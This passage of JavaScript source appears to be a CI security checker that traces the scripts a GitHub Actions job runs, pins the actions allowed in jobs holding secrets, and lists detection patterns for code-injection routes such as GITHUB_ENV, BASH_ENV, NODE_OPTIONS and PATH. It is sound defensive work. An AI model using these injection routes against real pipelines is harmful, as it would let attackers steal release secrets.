			const plain = commands.filter(c => !c.sub && c.words.length === 1 && c.start === 1 && c.redirects.length === 0 && new RegExp(`^${name}=`).test(c.words[0].text) && runsAlways(top, c.at) && alone(c));
			if (assignments !== 1 || plain.length !== 1) return false;
			const read = new RegExp(`\\$\\{?${name}(?!\\w)`).exec(spoken);
			return !read || read.index > plain[0].at;
		};
		for (const name of vars.keys()) if (!plainly(name)) elsewhere(name);
		// Where the shell is no longer in the folder the script started in (#1136): after the end of its first `cd` (or
		// pushd, popd, chdir: any command that names one, in a subshell `( … )` too, but not in a `$( … )`), anywhere in a function of a script that has
		// one, since a function runs when it is called, and everywhere in a script sourced or a trap set after one.
		const endOf = c => Math.max(c.at, ...[...c.words, ...c.redirects.map(r => r.target).filter(Boolean)].map(w => w.at + w.text.length));
		// The words as the shell passes them (`"cd"`, `\\cd`, `$CD`), and a `.` or `source`, since the script it reads can
		// change the folder for this one (#1136).
		const said = w => (w ? (resolveWord(w.text, vars) ?? w.text) : null);
		const moves = (words, depth) => {
			if (words.some(word => CHANGES_FOLDER.has(word)) || words[0] === '.' || (/^(builtin|command)$/.test(words[0]) && words[1] === '.')) return true;
			if (words[0] !== 'trap') return false;
			// A trap whose code, as the shell passes it, names one of them: a DEBUG trap runs it before every command
			// after, and any other when its signal comes (#1136).
			if (/(?:^|[\s;&|(){}`'"])(?:cd|pushd|popd|chdir|source|\.)(?=[\s;&|(){}`'"]|$)/.test(words.slice(1).join(' '))) return true;
			// And its code read as the shell reads it, each command as these are, so a cd however it is spelt there
			// (`c\d`, `X=1 \cd`), in a trap set by a trap too (#1160). Code this reader cannot read counts as a cd.
			return words.slice(1).some(code => {
				if (code === '--') return false;
				if (depth > 4) return true;
				let units;
				try {
					units = readShell(code);
				} catch {
					return true;
				}
				return commandsOf(units[0].tokens).some(inner => {
					const all = inner.words.map(said);
					let k = 0;
					while (k < all.length && /^[A-Za-z_]\w*(?:\[[^\]]*\])?\+?=/.test(all[k])) k++;
					return moves(all.slice(k), depth + 1);
				});
			});
		};
		const cds = commands.filter(c => !c.sub && moves(c.words.slice(c.start).map(said), 0));
		const firstCd = cds.length ? Math.min(...cds.map(endOf)) : Infinity;
		const bodies = functionBodies(units);
		const scope = ++scopes;
		for (const [at, , name] of bodies) state.functions.push({ scope, name, at, where: `${file}:${lineAt(at)}`, top: runsAlways(units[0].tokens, at) });
		const moved = at => Boolean(self?.moved) || (cds.length > 0 && (at >= firstCd || bodies.some(([from, to]) => at >= from && at <= to)));
		const selfAt = at => (self && moved(at) ? { ...self, moved: true } : self);
		for (const c of commands) run(c);

		function run(c) {
			const end = endOf(c);
			const where = `${file}:${lineAt(c.at)}: ${code.slice(c.at, end).replace(/\s+/g, ' ').slice(0, 120)}`;
			const fault = why => state.faults.push(`${where}: ${why}`);
			// A word as the shell passes it; one put together from a variable is recorded, and must be in double quotes.
			const unquotedAt = new Set();
			const literal = w => {
				if (!w) return null;
				const names = [];
				resolvedNames = names;
				let value;
				try {
					value = resolveWord(w.text, vars, 0, selfAt(w.at));
				} finally {
					resolvedNames = null;
				}
				if (value === null || !names.length) return value;
				for (const name of new Set(names)) state.named.push({ file, where, name });
				const unquoted = w.text.replace(/"(?:[^"\\]|\\.)*"/g, '').replace(/'[^']*'/g, '');
				if (/\$(?!['"])/.test(unquoted) && !unquotedAt.has(w.at)) {
					unquotedAt.add(w.at);
					fault('a command or script named by a variable outside double quotes, which bash splits at IFS: write it "$NAME"');
				}
				return value;
			};
			// The script's folder from `$0`, after the shell has left it: a relative `$0` names another file there.
			for (const w of c.words) {
				// An assignment's value, as the shell expands it there.
				const text = w.text.replace(/^[A-Za-z_]\w*(?:\[[^\]]*\])?\+?=/, '');
				if (!self || !moved(w.at) || resolveWord(text, vars, 0, selfAt(w.at)) !== null || resolveWord(text, vars, 0, { ...self, moved: false }) === null) continue;
				return fault(
					'the script\'s own folder from $0 after a cd (or in a function, or a trap, of a script with a cd, or in a script sourced after one), where a relative $0 names another file: take the folder before the first cd, absolute, into a variable (in zsh D="${0:A:h}") and use "$D"',
				);
			}
			let viaXargs = false;
			const stdin = name =>
				fault(
					viaXargs ? `${name} is given its script by xargs, which this check cannot follow`
					: c.redirects.some(r => r.op.startsWith('<<')) ? `a here-document fed to ${name}, which this check cannot follow`
					: `${name} reads its script from standard input, which this check cannot follow`,
				);
			const runScript = (path, kind, how) => script(path, kind, cwd, fault, how, self, sh);
			let k = c.start;
			while (k < c.words.length) {
				const name = literal(c.words[k]);
				if (name === null) return fault('a command whose name this check cannot resolve');
				if (name.startsWith('=')) return fault("a command written with = first, which zsh replaces with a program's path from PATH: name the program without the =");
				if (OUTSIDE_PROGRAMS.some(o => o.file === file && o.word === c.words[k].text && o.path === name)) return;
				// A package tool the text does not spell, which the search of the text for one would not see.
				if (/^(?:npm|npx|yarn|pnpm|pnpx|bun|bunx|node-gyp|corepack)$/.test(name.split('/').pop()) && withScripts(c.words[k].text).length === 0) {
					return fault(`runs ${name}, a package tool its text does not name`);
				}
				if (name.includes('/') && !name.startsWith('/')) return runScript(name, 'run');
				// A program by its absolute path: only in the system's own folders, never one the job could have made (#1136).
				if (name.startsWith('/') && !systemProgram(name)) {
					return fault(`runs ${name}, a program at an absolute path outside the system's own folders (${SYSTEM_FOLDERS.join(', ')}), which the job could have made itself: run a script of the checkout, or a program by its name from PATH`);
				}
				const base = name.split('/').pop();
				state.programs.push({ scope, at: c.at, where, name: base, words: c.words.slice(k + 1).map(w => w.text) });
				const wrapper = WRAPPERS[base];
				if (wrapper) {
					let i = k + 1;
					let operands = wrapper.operands ?? 0;
					for (; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) break;
						if (a === '--') {
							i++;
							break;
						}
						if (wrapper.stop?.includes(a)) return;
						if (wrapper.split?.includes(a)) {
							const line = literal(c.words[i + 1]);
							return line === null ? fault(`${base} ${a} with a command this check cannot resolve`) : shell(file, line, cwd, lineAt(c.at), vars, null, sh);
						}
						if (wrapper.values?.includes(a)) i++;
						else if (a.startsWith('-') && a.length > 1) continue;
						else if (wrapper.assignments && /^[A-Za-z_]\w*=/.test(a)) continue;
						else if (operands > 0) operands--;
						else break;
					}
					if (base === 'xargs') viaXargs = true;
					k = i;
					continue;
				}
				if (base === 'eval') return fault('eval, whose code this check cannot follow');
				if (base === '.' || base === 'source') return script(literal(c.words[k + 1]), 'shell', cwd, fault, 'source', selfAt(c.at), sh);
				if (base === 'trap') {
					// Its code is the word after `--`, as `moves` reads it too (#1160); `-p` and `-l` only print. Code this check
					// cannot resolve is refused, as eval is.
					let at = k + 1;
					const first = literal(c.words[at]);
					if (!c.words[at] || first === '-p' || first === '-l' || first === '-P') return;
					if (first === '--') at++;
					const action = literal(c.words[at]);
					// A trap's code runs later, when the shell may have left its folder.
					const later = self && cds.length ? { ...self, moved: true } : self;
					return action === null ? fault('trap with code this check cannot resolve') : shell(file, action, cwd, lineAt(c.at), vars, later, sh);
				}
				if (SHELLS.has(base)) {
					let code = false;
					let i = k + 1;
					for (; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) break;
						if (a === '-') return stdin(base);
						if (a === '--') {
							i++;
							break;
						}
						if (a === '--rcfile' || a === '--init-file') runScript(literal(c.words[++i]), 'shell');
						else if (/^--/.test(a)) continue;
						else if (/^[-+][a-zA-Z]+$/.test(a)) {
							if (a[0] === '-' && a.includes('c')) code = true;
							else if (a[0] === '-' && a.includes('s')) return stdin(base);
							if (a.endsWith('o') || a === '-O' || a === '+O') i++;
						} else break;
					}
					const arg = c.words[i];
					if (!arg) return code ? fault(`${base} -c with no code`) : stdin(base);
					if (!code) return runScript(literal(arg), 'shell', base);
					const text = literal(arg);
					return text === null ? fault(`${base} -c with code this check cannot resolve`) : shell(file, text, cwd, lineAt(arg.at), vars, null, POSIX_SHELLS.has(base));
				}
				if (base === 'node' || base === 'nodejs') {
					let code = null;
					let tests = false;
					let i = k + 1;
					for (; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) break;
						if (a === '-') return stdin(base);
						if (a === '--') {
							i++;
							break;
						}
						if (!a.startsWith('-')) break;
						const [flag, attached] = a.split(/=(.*)/s);
						const given = attached ?? (NODE_VALUES.has(flag) ? literal(c.words[++i]) : undefined);
						if (['-c', '--check'].includes(flag)) return;
						if (['-e', '--eval', '-p', '--print'].includes(flag)) {
							// The code is in the text the package-tool check reads; one in a variable is not.
							if (given === null) return fault(`node ${flag} with code this check cannot resolve`);
							code = given;
						}
						if (flag === '--test') tests = true;
						if (['-r', '--require', '--import', '--loader', '--experimental-loader'].includes(flag)) {
							if (given === null) fault(`node ${flag} with a module this check cannot resolve`);
							else if (/^\.{0,2}\//.test(given)) runScript(given, 'module');
						}
					}
					if (code !== null) {
						// The code's own imports, from the folder node runs in.
						for (const [, , spec] of code.matchAll(IMPORTS)) runScript(spec, 'module');
						for (const m of code.matchAll(DYNAMIC)) if (!m[1]) fault('node code with an import whose path this check cannot read');
						if (LOADS_BY_NAME.test(code)) fault('node code that loads a module or code by a name this check cannot read');
						return;
					}
					const rest = c.words.slice(i);
					if (!rest.length) return tests ? fault('node --test with no files, which runs files this check cannot list') : stdin(base);
					for (const arg of tests ? rest : rest.slice(0, 1)) runScript(literal(arg), 'module');
					return;
				}
				if (base === 'swift') {
					for (let i = k + 1; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) return fault('swift with an argument this check cannot resolve');
						if (a === '-') return stdin(base);
						if (a.startsWith('-')) continue;
						// A file to run, or a subcommand (build, package) of Swift's own.
						return a.endsWith('.swift') ? runScript(a, 'swift') : undefined;
					}
					return stdin(base);
				}
				if (INTERPRETERS.has(base)) {
					for (let i = k + 1; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) return fault(`${base} with an argument this check cannot resolve`);
						if (a === '-') return stdin(base);
						if (['-c', '-e', '-E', '-m'].includes(a)) return literal(c.words[i + 1]) === null ? fault(`${base} ${a} with code this check cannot resolve`) : undefined;
						if (a.startsWith('-')) continue;
						return runScript(a, 'other');
					}
					return stdin(base);
				}
				// A program outside the checkout, by name or by its full path, or a function of the script.
				if (base === 'git') state.git.push({ where, words: c.words.slice(k + 1).map(literal) });
				return;
			}
		}
	}

	/** `how` is the shell that runs a shell script (bash, zsh), or `source` for one read into its caller, which keeps the
	 * caller's `$0`, `callerSelf`. */
	function script(path, kind, cwd, fault, how, callerSelf, callerSh = false) {
		if (path === null || path === '') return fault('runs a script whose path this check cannot resolve');
		if (path.startsWith('/')) return kind === 'run' ? undefined : fault(`runs ${path}, a script outside the checkout`);
		const full = path.startsWith(SELF) ? posix.normalize(path.slice(SELF.length)) : posix.normalize(posix.join(cwd, path));
		if (full === '..' || full.startsWith('../')) return fault(`runs ${path.replace(SELF, '')}, outside the checkout`);
		if (state.scripts.has(full)) {
			if (state.scripts.get(full).type === 'module') state.entries.add(full);
			return;
		}
		const text = readScript(full);
		if (text === null) return fault(`runs ${path.replace(SELF, '')}, which is no file of the checkout`);
		const type = kind === 'run' ? typeOf(text) : kind;
		const first = text.split('\n')[0];
		// Its #! line, one of those used today, for a script run by its path or read as shell (#1196's read).
		if (first.startsWith('#!') && (type === null || (type === 'shell' && SHEBANGS[first] !== 'shell'))) {
			return fault(`runs ${path.replace(SELF, '')}, whose first line ${first} is not among the #! lines this check reads (${Object.keys(SHEBANGS).join(', ')}), so another program may run it: start it with one of them`);
		}
		if (kind === 'run' && !first.startsWith('#!')) fault(`runs ${path.replace(SELF, '')}, which has no #! line, so what reads it depends on what runs it: start it with one of ${Object.keys(SHEBANGS).join(', ')}`);
		const zsh = how === 'zsh' || (kind === 'run' && first === '#!/bin/zsh') || (how === 'source' && Boolean(callerSelf?.zsh));
		// Read as sh reads it where sh runs it: by sh, dash or ksh, or with no #! line by a caller sh runs.
		const sh = POSIX_SHELLS.has(how) || ((how === 'source' || (kind === 'run' && !first.startsWith('#!'))) && callerSh);
		state.scripts.set(full, { type, text, zsh });
		breaks(full, text);
		if (type === 'shell') shell(full, text, cwd, 1, new Map(), how === 'source' ? callerSelf : { folder: posix.dirname(full), zsh }, sh);
		if (type === 'module') {
			state.entries.add(full);
			module(full, text);
		}
	}

	function module(path, text) {
		const edges = new Set();
		state.imports.set(path, edges);
		for (const [, , spec] of text.matchAll(IMPORTS)) {
			const target = ['', '.ts', '.mts', '.js', '.mjs', '.cjs', '/index.js']
				.map(ending => posix.normalize(posix.join(posix.dirname(path), spec + ending)))
				.find(candidate => state.scripts.has(candidate) || readScript(candidate) !== null);
			if (!target) continue;
			edges.add(target);
			if (state.scripts.has(target)) continue;
			const imported = readScript(target);
			state.scripts.set(target, { type: 'module', text: imported });
			breaks(target, imported);
			module(target, imported);
		}
		const excepted = DYNAMIC_EXCEPTIONS.filter(e => e.path === path);
		const lines = text.split('\n');
		for (const e of excepted) {
			const found = lines.filter(line => line.trim() === e.line).length;
			if (found !== 1) state.faults.push(`${path}: the line excepted for ${e.why} is there ${found} times, not once: read the change, then update DYNAMIC_EXCEPTIONS`);
		}
		// Every line, comments too: a `/*` inside a string or a template literal would make a line of code starting `*` look
		// like one (#1186), and no comment of a real module names a way to load by a name it does not spell.
		lines.forEach((line, i) => {
			const where = `${path}:${i + 1}: ${line.trim().slice(0, 120)}`;
			if (LOADS_BY_NAME.test(line)) state.faults.push(`${where}: a way to load a module, a binding or code by a name this check cannot read`);
			for (const m of line.matchAll(DYNAMIC)) {
				if (m[1] || excepted.some(e => line.trim() === e.line)) continue;
				state.faults.push(`${where}: an import or require whose path this check cannot read`);
			}
		});
	}

	function breaks(path, text) {
		text.split('\n').forEach((line, i) => {
			if (OTHER_BREAKS.test(line)) state.faults.push(`${path}:${i + 1}: a line break other than LF (CR, U+0085, U+2028 or U+2029), which this check does not follow`);
		});
	}
}

/** The `#!` lines a script of the checkout may start with, exactly, and how each is read: the ones used today (the
 * security read of #1196). A script run by its path is read as its `#!` line says, as the system runs it, never by its
 * name: a `.sh` whose first line names python3 is python. */
const SHEBANGS = { '#!/bin/bash': 'shell', '#!/bin/zsh': 'shell', '#!/usr/bin/env node': 'module' };

/** How a script run by its path is read: by its `#!` line, on SHEBANGS, or null for one that is not; and as shell
 * with none, since the shell that runs it then reads it itself (#1136). */
function typeOf(text) {
	if (!text.startsWith('#!')) return 'shell';
	return SHEBANGS[text.split('\n')[0]] ?? null;
}

/** A module and every module it imports, directly or through others. */
function closure(entry, imports, seen = new Set([entry])) {
	for (const next of imports.get(entry) ?? []) {
		if (!seen.has(next)) {
			seen.add(next);
			closure(next, imports, seen);
		}
	}
	return seen;
}

/** Each `run:` script of a job's steps: its code, the folder it runs in and the line of the workflow it starts on, and
 * each step's lines with its script. And what this check cannot follow in them, naming the line: a `run:` written
 * another way than one line or a literal block (`|`), a shell of the step's own, a working directory it cannot resolve,
 * a local action, the job's `defaults`. With `readDefaults`, a job's defaults written as exactly `defaults:`, `run:`,
 * `working-directory: <folder>` give its steps their folder (relay.yml's); any other defaults are refused still.
 * release.yml's jobs are read without it, as before #1136: none has defaults. */
function runScripts(j, file, { readDefaults = false } = {}) {
	const sources = [];
	const faults = [];
	const steps = [];
	const line = i => j.first + i;
	const body = j.body;
	let folder = '.';
	body.forEach((text, i) => {
		if (!/^ {4}defaults:/.test(text)) return;
		const next = body.slice(i + 1).filter(other => other.trim() && !/^\s*#/.test(other));
		const given = /^ {8}working-directory: ([\w./-]+)$/.exec(next[1] ?? '')?.[1];
		if (readDefaults && bare(text) === '    defaults:' && next[0] === '      run:' && given && !/^ {5}/.test(next[2] ?? '')) folder = posix.normalize(given);
		else faults.push(`${file}:${line(i)}: ${text.trim()}: the job's defaults, which this check does not read`);
	});
	const starts = body.flatMap((text, i) => (/^ {6}- /.test(text) ? [i] : []));
	starts.forEach((start, n) => {
		const end = starts[n + 1] ?? body.length;
		const key = name => {
			const i = body.slice(start, end).findIndex(text => new RegExp(`^(?: {6}- | {8})${name}:`).test(text));
			return i < 0 ? null : { i: start + i, value: value(body[start + i].replace(new RegExp(`^(?: {6}- | {8})${name}:`), '')) };
		};
		const uses = key('uses');
		if (uses && /^["']?\.\//.test(uses.value)) faults.push(`${file}:${line(uses.i)}: ${body[uses.i].trim()}: a local action, which this check does not follow`);
		const shell = key('shell');
		// Only bash, which a step's script runs in by default: sh, which is dash on Ubuntu, reads some of it otherwise.
		if (shell && shell.value !== 'bash') faults.push(`${file}:${line(shell.i)}: ${body[shell.i].trim()}: a shell of the step's own, which this check does not read`);
		const run = key('run');
		const step = { text: body.slice(start, end).join('\n'), line: line(start), key, code: null };
		steps.push(step);
		if (!run) return;
		const own = key('working-directory');
		let cwd = folder;
		if (own) {
			const path = /^(["']?)([\w./-]+)\1$/.exec(own.value)?.[2];
			if (!path) return faults.push(`${file}:${line(own.i)}: ${body[own.i].trim()}: a working directory this check cannot resolve`);
			cwd = posix.normalize(path);
		}
		if (/^\|[-+0-9]*$/.test(run.value)) {
			const lines = [];
			for (const text of body.slice(run.i + 1, end)) {
				if (text.trim() && /^ */.exec(text)[0].length <= 8) break;
				lines.push(text);
			}
			const indent = Math.min(...lines.filter(text => text.trim()).map(text => /^ */.exec(text)[0].length));
			step.code = lines.map(text => text.slice(indent)).join('\n');
			sources.push({ file, code: step.code, cwd, line: line(run.i + 1) });
			return;
		}
		const next = body.slice(run.i + 1, end).find(text => text.trim() && !/^\s*#/.test(text));
		if (/^[>"']/.test(run.value) || (next && /^ */.exec(next)[0].length > 8)) {
			return faults.push(`${file}:${line(run.i)}: ${body[run.i].trim()}: a run: written another way than one plain line or a block (|), which this check does not read`);
		}
		step.code = run.value;
		sources.push({ file, code: run.value, cwd, line: line(run.i) });
	});
	return { sources, faults, steps };
}

/** What the release checks read: the workflow's text, its jobs, those that hold the keys, and the scripts of the
 * checkout, with `files` standing in for some or adding others ({ path: text }). Throws for a workflow the reader
 * cannot follow. */
function releaseContext(text, files = {}) {
	const release = jobs(text);
	const holdsKeys = [...release].filter(([, j]) => j.secrets || j.environment).map(([name]) => name);
	const readScript = path => (Object.hasOwn(files, path) ? files[path] : readOr(path));
	return { text, release, holdsKeys, readScript };
}

/** Every script the jobs that hold the keys run, followed as `follow` does, with what the steps' reader found too. */
function followKeyHolders({ text, release, holdsKeys, readScript }) {
	const read = holdsKeys.map(name => runScripts(release.get(name), '.github/workflows/release.yml'));
	const followed = follow(read.flatMap(r => r.sources), readScript);
	followed.faults.unshift(...read.flatMap(r => r.faults));
	followed.faults.push(...namedFaults(followed));
	// The workflow's own defaults, wherever they stand, could give every step a shell or a folder of their own.
	text.split('\n').forEach((line, i) => {
		if (/^defaults:/.test(line)) followed.faults.unshift(`.github/workflows/release.yml:${i + 1}: ${line.trim()}: the workflow's defaults, which this check does not read`);
	});
	return followed;
}

// ---------------------------------------------------------------------------------------------------------------------
// What a job that holds a key may load besides its own steps (#1136): the actions it uses, and nothing that makes a
// later step, a shell or node load code of its own choosing.

const CHECKOUT = 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1';
const SETUP_NODE = 'actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1';

/** The actions each job that holds a key uses, in every workflow, by name and pinned commit exactly as the workflow has
 * them (the version is the comment beside each there), each with what it is given: its `with:` inputs, each line as
 * GitHub reads it (a key's line without its comment, a block value's lines without their indentation), in order. A job
 * that holds a key is one the workflow gives a secret, an environment or a token that can write (`holdsAKey`). An
 * action added to such a job, pinned to another commit or given other inputs (checkout's `repository:` and `ref:`, which
 * would check out and run another repository's scripts; setup-node's `mirror:`, which would fetch the Node the app ships
 * from another server) fails until it is added here in the same change, where a reviewer sees it; so does a job that
 * comes to hold a key. Each entry must be used, so that the list stays what the jobs run (#1160). */
const KEY_HOLDER_ACTIONS = {
	'ci.yml': {
		changes: [{ uses: CHECKOUT, with: ['fetch-depth: 2', 'persist-credentials: false'] }],
		'engine-second-route': [],
	},
	'relay.yml': {
		development: [{ uses: CHECKOUT, with: ['persist-credentials: false'] }, { uses: SETUP_NODE, with: ['node-version: 26'] }],
		production: [{ uses: CHECKOUT, with: ['persist-credentials: false'] }, { uses: SETUP_NODE, with: ['node-version: 26'] }],
	},
	'release.yml': {
		release: [
			{ uses: CHECKOUT, with: ['fetch-depth: 0', 'persist-credentials: false'] },
			{ uses: SETUP_NODE, with: ['node-version: 26', 'package-manager-cache: false'] },
			{
				uses: 'actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9',
				with: [
					'name: release', 'path: |', 'app/build/release/pi2-*.dmg', 'app/build/release/pi2-*.zip', 'app/build/release/appcast.xml',
					'app/build/release/notes.md', 'if-no-files-found: error', 'retention-days: 1', 'compression-level: 0',
				],
			},
		],
		// Its token can write the repository's releases and its runs (#1160).
		draft: [{ uses: 'actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333', with: ['artifact-ids: ${{ needs.release.outputs.artifact }}', 'path: release'] }],
	},
	// Its token can rerun and cancel the repository's runs. Checked out at the default branch's commit, never the head of
	// the run it was called for, whose scripts would then run with that token.
	'rerun.yml': {
		rerun: [{ uses: CHECKOUT, with: ['ref: ${{ github.sha }}', 'persist-credentials: false'] }],
	},
	// Its token can write issues. No action.
	'issue-labels.yml': {
		labels: [],
	},
};

/** The workflow's own `permissions:`, as `readPermissions` reads a job's, or null when it has none. */
function workflowPermissions(text) {
	const lines = text.split('\n');
	const at = lines.findIndex(line => /^permissions\s*:/.test(line));
	if (at < 0) return null;
	const end = lines.findIndex((line, i) => i > at && /^[^\s#]/.test(line));
	return readPermissions(lines.slice(at, end < 0 ? lines.length : end).map(line => `    ${line}`));
}

/** Whether a job holds a key: a secret, an environment, or a token that can write, by its own `permissions:` or the
 * workflow's (`top`). One with neither gets the repository's default, which can be to write (#1160). */
const holdsAKey = (j, top) => {
	const permissions = j.permissions ?? top;
	return Boolean(j.secrets || j.environment || permissions === null || Object.values(permissions).some(access => access !== 'read' && access !== 'none'));
};

/** Each step of a job that uses an action: what it uses, the line of the workflow it is on, its `with:` as
 * KEY_HOLDER_ACTIONS holds it, and why its inputs could not be read so, or null. */
function actionSteps(j) {
	const found = [];
	const starts = j.body.flatMap((text, i) => (/^ {6}- /.test(text) ? [i] : []));
	starts.forEach((start, n) => {
		const lines = j.body.slice(start, starts[n + 1] ?? j.body.length);
		const structural = new Set(structuralLines(lines.join('\n')).map(({ number }) => number - 1));
		const at = lines.findIndex(line => !/^\s*#/.test(line) && USES.test(line));
		if (at < 0) return;
		const step = { uses: USES.exec(lines[at])[1], line: j.first + start + at, with: [], fault: null, env: null };
		const keyAt = name => lines.findIndex((line, i) => structural.has(i) && new RegExp(`^(?: {6}- | {8})${name}:`).test(line));
		const env = keyAt('env');
		if (env >= 0) step.env = { line: j.first + start + env, text: lines[env].trim() };
		const given = keyAt('with');
		if (given >= 0) {
			const inline = bare(lines[given]).replace(/^(?: {6}- | {8})with:/, '').trim();
			if (inline !== '' && inline !== '{}') step.fault = `its with: written as ${inline}, which this check cannot read as inputs`;
			for (let i = given + 1; i < lines.length; i++) {
				const line = lines[i];
				if (structural.has(i)) {
					if (line.trim() === '' || /^\s*#/.test(line)) continue;
					if (/^ */.exec(line)[0].length <= 8) break;
					step.with.push(bare(line).trim());
				} else if (line.trim() !== '') step.with.push(line.trim());
			}
		}
		found.push(step);
	});
	return found;
}

/** The git commands a script may run before the step that reads the copy of KEY_HOLDER_COPIES out of git's objects:
 * ones that read, and change nothing of what `HEAD^1:` names (#1160). */
const READ_ONLY_GIT = new Set(['cat-file', 'diff', 'diff-tree', 'ls-files', 'ls-tree', 'log', 'merge-base', 'rev-list', 'rev-parse', 'show']);
/** git's own folder, or what in it says what a name means (replace refs), named on a line. */
const GIT_FOLDER = /(?<![\w.-])\.git(?![\w.-])|\brefs\/replace\b/;

/** The ways a short name (`ENV`, `PATH`) is set, as a pattern for a line: as a key (`ENV:` in YAML or a JavaScript
 * object, quoted or not, not `${ENV:-x}`), an assignment word (`ENV=`, `env ENV=x`, `export ENV=x`), a property set
 * (`.ENV =`, `["ENV"] =`, `Reflect.set(o, "ENV", …)`), a JavaScript shorthand (`{ ENV }`), named by `export`,
 * `declare`, `typeset`, `readonly`, `local`, `read`, `printf -v`, `for`, `select` or `getopts`, or by `${ENV=x}` and
 * `${ENV:=x}`. Not as part of a longer name (`ENVIRONMENT`), nor where it is only read (`$ENV`). */
const setting = name => new RegExp([
	String.raw`(?<![\w$.-])(?<!\$\{)(["'\x60]?)${name}\1\s*:(?![:=?+-])`,
	String.raw`(?<![\w$.-])${name}(?:\[[^\]]*\])?\+?=(?!=)`,
	String.raw`\.${name}\s*=(?!=)|\[\s*(["'\x60])${name}\2\s*\]\s*=(?!=)`,
	String.raw`\b(?:export|declare|typeset|readonly|local|read|printf\s+-v|for|select|getopts)\b[^\n;&|#]*?(?<![\w$.-])${name}\b`,
	String.raw`\$\{${name}:?=`,
	// #1160: the ways the third read found that the others miss.
	String.raw`\b(?:Reflect|Object)\s*\.\s*(?:set|defineProperty)\s*\([^)]*?(["'\x60])${name}\3`,
	String.raw`(?<!\$)\{\s*${name}\s*[,}]|,\s*${name}\s*[,}]`,
].join('|'));

/** A line that sets a name of git's own environment (GIT_DIR, GIT_EXTERNAL_DIFF, GIT_CONFIG_COUNT…), as `setting` reads one
 * (#1186), or the folders git reads its configuration from (HOME, XDG_CONFIG_HOME: the security read of #1196). */
const GIT_SETTING = setting('(?:GIT_\\w*|HOME|XDG_CONFIG_HOME)');
const RUBY_STARTUP = ['RUBYLIB', 'RUBYOPT', 'GEM_PATH', 'GEM_HOME', 'XDG_DATA_HOME', 'RUBYGEMS_GEMDEPS'];
const RUBY_CLEAN_ENV = RUBY_STARTUP.map(name => `-u ${name}`).join(' ');
const RUBY_WORKFLOW_ARGS = '--disable=gems,rubyopt -ryaml scripts/ci-workflow-diff.rb "$base_workflow" "$head_workflow"';
const RUBY_WORKFLOW_TIMEOUT = `-s KILL 3 ruby ${RUBY_WORKFLOW_ARGS}`;

/** Names a job that holds a key may not set or write, in its text, the workflow's text outside its jobs, or any script
 * it runs, each with the pattern that finds it on a line. A file the runner reads between steps (`GITHUB_ENV`,
 * `GITHUB_PATH`, or their folder by its name), and the variables that make a shell or node load a file first
 * (`BASH_ENV`, `ENV`, `NODE_OPTIONS`). Each long name is matched as a word wherever it stands, read or written, which no
 * real file does. `ENV` is a short word, matched only where it is set (`setting`). And `PATH` (zsh's `path` too), set in
 * a shell script or a job's env:, which decides what program a command by its name runs (#1160): not in a module, which
 * gives its children a PATH of their own (check-release-build.mts, deploy.mjs), and whose programs' names this reading
 * does not see anyway. Each with the files it is looked for in (`all`, or `shell`: shell and YAML), and why. */
const LOADS_CODE = [
	['GITHUB_ENV', /\bGITHUB_ENV\b/],
	['GITHUB_PATH', /\bGITHUB_PATH\b/],
	['the folder GITHUB_ENV and GITHUB_PATH are in', /_runner_file_commands\b/],
	['BASH_ENV', /\bBASH_ENV\b/],
	['NODE_OPTIONS', /\bNODE_OPTIONS\b/],
	// The pinned Ruby call in CI may name these with env -u; nothing in its key-holding job may set them.
	...RUBY_STARTUP.map(name => [name, setting(name), 'all', 'which can load other code into Ruby', true]),
	['ENV', setting('ENV')],
	['PATH', setting('PATH'), 'shell', "which decides what program a command by its name runs: run a program by its name from the PATH the job was given, or a script of the checkout by its path"],
	["PATH (zsh's path)", setting('path'), 'zsh', "which in zsh is PATH as a list, and decides what program a command by its name runs: run a program by its name from the PATH the script was given"],
].map(([name, pattern, files = 'all', why = 'which would load code of its own into a later step', rubyOnly = false]) => ({ name, pattern, files, why, rubyOnly }));

/** Each line of `text` that sets or writes one of LOADS_CODE's names, as `where:line: text: name`. In shell and YAML
 * (not `slashes`), whole-line `#` comments are left out, and each line is read a second time as the shell puts it
 * together: with the lines a `\` at their end carries it on to, and without quotes and backslashes, so that a name spelt
 * in pieces (`BA""SH_ENV`, `E\NV`, `"$GITHUB\` then `_ENV"`) is found too (#1160). In a module or Swift, every line, its
 * comments too: a `/*` or `//` inside a string or a template literal would make a line of code look like one, and no
 * comment of a real file names these (#1160). `zsh` for a script zsh runs; `yaml` for a workflow's text, whose comments
 * are its structure's and its scripts' (`yamlComments`, #1186). */
function loadsCode(text, where, first = 1, slashes = false, zsh = false, yaml = false, usesRuby = false) {
	const found = [];
	const lines = text.split('\n');
	const comments = slashes ? lines.map(() => false) : yaml ? yamlComments(text) : commentLines(text, false);
	const kinds = new Set(['all', ...(slashes ? [] : ['shell']), ...(zsh ? ['zsh'] : [])]);
	lines.forEach((line, i) => {
		if (comments[i]) return;
		const readings = [line];
		if (!slashes) {
			let joined = line;
			for (let k = i; /(?:^|[^\\])(?:\\\\)*\\$/.test(joined) && k + 1 < lines.length; ) joined = joined.slice(0, -1) + lines[++k].trimStart();
			readings.push(joined.replace(/["'\\]/g, ''));
		}
		for (const { name, pattern, files, why, rubyOnly } of LOADS_CODE) {
			if ((!rubyOnly || usesRuby) && kinds.has(files) && readings.some(reading => pattern.test(reading))) found.push(`${where}:${first + i}: ${line.trim().slice(0, 120)}: sets or writes ${name}, ${why}`);
		}
	});
	return found;
}

/** Scripts a job that holds a key runs in a way `follow` cannot, each by the one command that runs it, the file of the
 * checkout it is a copy of, which is followed in its place, and why. The command must be run once, from inside `step`,
 * the whole step that writes the copy and runs it: each of its lines that is not blank or a YAML comment (every line of
 * its script is held, those starting `#` too, #1160), without its indentation, in this order and nothing else, its `env:` and its whole script included, which must be in the workflow
 * exactly once. So any change to that step fails the test until the copy of it here is changed in the same change, where
 * a reviewer reads it: a function or a variable set before the lines that write the copy changes what they do. Every
 * other line of the workflow, or of a script its job runs, that names the copy (`names`) is refused, so that nothing
 * else writes it: following `copy` in its place then holds what runs (#1136). */
